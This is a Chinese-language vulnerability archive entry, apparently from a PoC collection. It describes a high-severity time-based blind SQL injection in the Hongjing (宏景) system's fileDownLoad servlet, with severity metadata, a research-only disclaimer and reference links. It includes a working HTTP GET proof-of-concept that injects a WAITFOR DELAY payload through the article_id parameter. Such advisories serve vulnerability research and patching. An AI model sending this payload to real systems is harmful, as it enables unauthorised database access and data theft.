---
title: 宏景系统 /templates/attestation/../../servlet/performance/fileDownLoad SQL 注入漏洞
cve: ''
severity: 高危
type: SQL注入,盲注
vendor: 宏景
product: 宏景系统
published: '2026-02-25'
poc: Public
language: http
source: https://gobysec.net/updates#
biupoc_url: https://poc.biu.life/ti/U1m6jqlSQwcCOdmQ3lxCysZd1sdMS_8AgoPF61Dr2uM88Wv7jZNNtAc6uQ4DL3-zBcKdyAwQ6AJz3DscHk5TEnz3jYEFGXvXsYFm1Be3iF40mCnEwHcZpJVK2H4cxfx3X9H-R1M1G0ieu3Kz0Jhb0rI
references:
- https://cn-sec.com/archives/2381335.html
- https://www.ddpoc.com/DVB-2024-5951.html
- https://cn-sec.com/archives/2443447.html
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/%E5%AE%8F%E6%99%AFOA/%E5%AE%8F%E6%99%AFHCM-downlawbase%E6%8E%A5%E5%8F%A3%E5%AD%98%E5%9C%A8SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md
- https://www.cnblogs.com/pursue-security/p/17704093.html
- https://blog.csdn.net/weixin_43981050/article/details/135957930
---

# 宏景系统 /templates/attestation/../../servlet/performance/fileDownLoad SQL 注入漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/U1m6jqlSQwcCOdmQ3lxCysZd1sdMS_8AgoPF61Dr2uM88Wv7jZNNtAc6uQ4DL3-zBcKdyAwQ6AJz3DscHk5TEnz3jYEFGXvXsYFm1Be3iF40mCnEwHcZpJVK2H4cxfx3X9H-R1M1G0ieu3Kz0Jhb0rI) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **漏洞类型**：SQL注入,盲注
- **影响产品**：宏景系统
- **收录日期**：2026-02-25
- **PoC 状态**：Public

## 描述

宏景系统 servlet/performance/fileDownLoad 接口存在SQL时间盲注漏洞，攻击者可通过构造恶意 article_id 参数注入SQL语句，利用 WAITFOR DELAY 实现时间延迟，获取数据库敏感信息，进一步可能导致系统被入侵控制。

## PoC

```http
GET /templates/attestation/../../servlet/performance/fileDownLoad?article_id=1%3BWAITFOR+DELAY+%270%3A0%3A3%27-- HTTP/1.1
```

独立文件：[`pocs/2026/2026_宏景系统-templates-attestation-servlet-performance-filedownload-sql-注入漏洞.http`](../../pocs/2026/2026_宏景系统-templates-attestation-servlet-performance-filedownload-sql-注入漏洞.http)


## 参考链接

- 来源：https://gobysec.net/updates#
- https://cn-sec.com/archives/2381335.html
- https://www.ddpoc.com/DVB-2024-5951.html
- https://cn-sec.com/archives/2443447.html
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/%E5%AE%8F%E6%99%AFOA/%E5%AE%8F%E6%99%AFHCM-downlawbase%E6%8E%A5%E5%8F%A3%E5%AD%98%E5%9C%A8SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md
- https://www.cnblogs.com/pursue-security/p/17704093.html
- https://blog.csdn.net/weixin_43981050/article/details/135957930
